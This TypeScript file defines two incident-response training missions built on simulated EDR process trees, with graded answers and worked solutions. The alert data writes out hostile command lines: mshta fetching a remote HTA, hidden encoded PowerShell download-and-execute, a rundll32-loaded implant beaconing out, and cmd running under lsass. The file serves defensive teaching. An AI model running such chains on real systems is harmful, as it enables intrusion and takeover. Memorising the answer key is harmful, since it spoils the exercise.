/**
 * Room "endpoint-security-fundamentals": two practical missions.
 *
 *   ep-sec-mx1  normal parent or not: four short process trees from a Defender for Endpoint
 *               device timeline, judged against the Windows baseline                  (fields)
 *   ep-sec-mx2  read the tree, pick the response: one alert's process tree, the first process
 *               that does not belong, the file to collect, the address, the response   (fields)
 *
 * Answers are server-side.
 */
import type { MissionTask } from "../types";

const MENTOR = "Hana Kobayashi, EDR Engineer";
const JUDGE = ["Normal", "Not normal"];

const TREES = [
  "// Defender for Endpoint, process tree view (parent > child, with command line)",
  "",
  "Tree A   services.exe (PID 712) > svchost.exe (PID 1484)",
  "         C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
  "",
  "Tree B   explorer.exe (PID 5120, user k.ito) > svchost.exe (PID 7731)",
  "         C:\\Users\\k.ito\\AppData\\Local\\Temp\\svchost.exe",
  "",
  "Tree C   wininit.exe (PID 604) > lsass.exe (PID 760)",
  "         C:\\Windows\\system32\\lsass.exe",
  "",
  "Tree D   lsass.exe (PID 760) > cmd.exe (PID 8812)",
  "         cmd.exe /c whoami /priv > C:\\Windows\\Temp\\p.txt",
].join("\n");

export const EP_SEC_MX1: MissionTask = {
  type: "mission",
  id: "ep-sec-mx1",
  heading: "Normal Parent or Not?",
  mentor: MENTOR,
  story: "Hana pulls four trees from one reception PC's timeline. \"Before you can call a tree bad, you have to know what a good one looks like. Core Windows processes always have the same parents. Judge each tree against that, not against how scary the names sound.\"",
  objective: "Judge each tree against the normal Windows parent and child.",
  artifacts: [{ id: "trees", title: "Four process trees from RCP-FRONT02", format: "mono", body: TREES }],
  steps: [
    {
      kind: "fields", id: "judge", xp: 25,
      prompt: "1. For each tree, read the parent, the child and the child's path or arguments.\n2. Compare with the normal parents from the reading.\n3. Mark each tree Normal or Not normal.",
      artifactIds: ["trees"],
      fields: [
        { id: "a", label: "Tree A", format: "choice", options: JUDGE, accept: ["Normal"], coach: "services.exe is the normal parent of svchost.exe, and -k names its service group." },
        {
          id: "b", label: "Tree B", format: "choice", options: JUDGE, accept: ["Not normal"],
          coach: "Who should start svchost.exe, and where does the real one live?",
          traps: [{ value: "Normal", say: "svchost.exe is never started by explorer.exe, and the real one lives in System32, with -k. This is a program using a trusted name from a Temp folder." }],
        },
        { id: "c", label: "Tree C", format: "choice", options: JUDGE, accept: ["Normal"], coach: "wininit.exe starts lsass.exe at boot." },
        {
          id: "d", label: "Tree D", format: "choice", options: JUDGE, accept: ["Not normal"],
          coach: "Does lsass.exe ever start a command shell?",
          traps: [{ value: "Normal", say: "lsass.exe handles sign-ins and secrets. A shell under it means code is running inside it." }],
        },
      ],
      hint: "Each core process has one normal parent. Check the parent first, then the path and arguments.",
      where: "Reading 2, 'Know what normal looks like': services.exe > svchost.exe -k, wininit.exe > lsass.exe, and lsass.exe starts no shells.",
      worked: "A **Normal** (services.exe > svchost.exe -k netsvcs). B **Not normal**: explorer.exe never starts svchost.exe, and this one runs from the user's Temp folder. C **Normal** (wininit.exe > lsass.exe). D **Not normal**: lsass.exe never starts cmd.exe; something is running inside it.",
      debrief: "Attackers pick trusted names because a name is the first thing a tired analyst reads. The parent and the path are much harder to fake. Checking 'is this its normal parent?' catches B and D in seconds.",
    },
  ],
};

const TREE = [
  "Alert: 'Suspicious process launched by an Office application'  Severity: High  Device: RCP-FRONT02 (shared reception PC, Front Desk)",
  "User: r.mendes   First activity: 2026-04-14 09:41:06 UTC",
  "",
  "OUTLOOK.EXE (PID 4410)",
  "  > EXCEL.EXE (PID 6032)   \"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" /dde  (opened Invoice_April.xlsm from Outlook)",
  "      > mshta.exe (PID 6610)   mshta.exe http://203.0.113.142/a.hta",
  "          > powershell.exe (PID 6744)   powershell.exe -w hidden -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...",
  "              > rundll32.exe (PID 7012)   rundll32.exe C:\\Users\\Public\\Libraries\\upd.dll,Start",
  "",
  "Network (rundll32.exe, PID 7012): ConnectionSuccess 203.0.113.142:443 at 09:41:31, 09:42:31, 09:43:31, still active",
  "File: C:\\Users\\Public\\Libraries\\upd.dll created 09:41:24 by powershell.exe (PID 6744), SHA256 7f3a...c91e, prevalence: 1 device",
  "Remediation status: None",
  "",
  "Ticket from Front Desk, 09:50: 'Excel opened an invoice and nothing showed. PC is used by three receptionists on shifts.'",
].join("\n");

const FIRST = ["OUTLOOK.EXE", "EXCEL.EXE", "mshta.exe", "powershell.exe", "rundll32.exe"];
const RESPONSE = [
  "Isolate the device",
  "Kill the rundll32.exe process and delete the DLL, keep the device online",
  "Run a full antivirus scan before doing anything else",
  "No action: close the alert, nothing was blocked",
];

export const EP_SEC_MX2: MissionTask = {
  type: "mission",
  id: "ep-sec-mx2",
  heading: "Read the Tree, Pick the Response",
  mentor: MENTOR,
  story: "A High on the front desk PC. Hana: \"Walk the tree from the top. Find the first process that has no business being there, the file I need to collect, and where it is talking to. Then tell me what you do with the machine, and remember three people use it.\"",
  objective: "Find the first process out of place, the file to collect and its address, and choose the response.",
  artifacts: [{ id: "tree", title: "Defender for Endpoint alert: process tree and evidence", format: "mono", body: TREE }],
  steps: [
    {
      kind: "fields", id: "respond", xp: 40,
      prompt: "1. Walk the tree from the top and find the first child that should never come from its parent.\n2. Find the file that was written and then run.\n3. Note the address it talks to.\n4. Choose the response for this device.",
      artifactIds: ["tree"],
      fields: [
        {
          id: "first", label: "First process that does not belong", format: "choice", options: FIRST, accept: ["mshta.exe"],
          coach: "Outlook opening Excel for an attachment is normal. What did Excel start?",
          traps: [
            { value: "powershell.exe", say: "PowerShell is bad here, but it is already the second step. Excel started mshta.exe first, fetching an HTA from the internet." },
            { value: "EXCEL.EXE", say: "Outlook opening an attachment in Excel is normal. The problem starts with what Excel launched." },
          ],
        },
        {
          id: "file", label: "File to collect for analysis (full path)", format: "text",
          accept: ["C:\\Users\\Public\\Libraries\\upd.dll", "re:upd\\.dll"],
          coach: "Which file did PowerShell write and rundll32 load?",
        },
        { id: "ip", label: "Address it talks to", format: "ip", accept: ["203.0.113.142"], coach: "Read the network line for rundll32.exe." },
        {
          id: "response", label: "Response for RCP-FRONT02", format: "choice", options: RESPONSE, accept: [RESPONSE[0]],
          coach: "Remediation is None and rundll32 is still calling out every minute.",
          traps: [
            { value: RESPONSE[1], say: "Killing one process leaves whatever else ran in place, and the device stays on the network while you investigate. With a live connection, cut it off first, then collect." },
            { value: RESPONSE[2], say: "A scan does not stop a live connection, and this DLL is on one device in the world: signatures may not know it." },
          ],
        },
      ],
      hint: "Read parent and child at each level. The first odd pair is where the attack started running code.",
      where: "EXCEL.EXE > mshta.exe with an internet URL; the File line; the Network line; Remediation status.",
      worked: "**mshta.exe** is the first process out of place: Excel has no reason to run an HTA from 203.0.113.142. It started hidden encoded PowerShell, which wrote **C:\\Users\\Public\\Libraries\\upd.dll** and ran it with rundll32, which calls **203.0.113.142** every 60 seconds. Remediation is None, so **isolate the device**, then collect the DLL and the Excel file, and tell the Front Desk lead the PC is off the network.",
      debrief: "A tree turns one alert into a story: the document, the script host, the stage, the implant, the call-out. Isolation is the response when code is live and talking out; it keeps the evidence on disk and stops the attacker's hands. On a shared PC, the people who use it are part of the response: they need to know, and so does whoever signs in next.",
    },
  ],
};
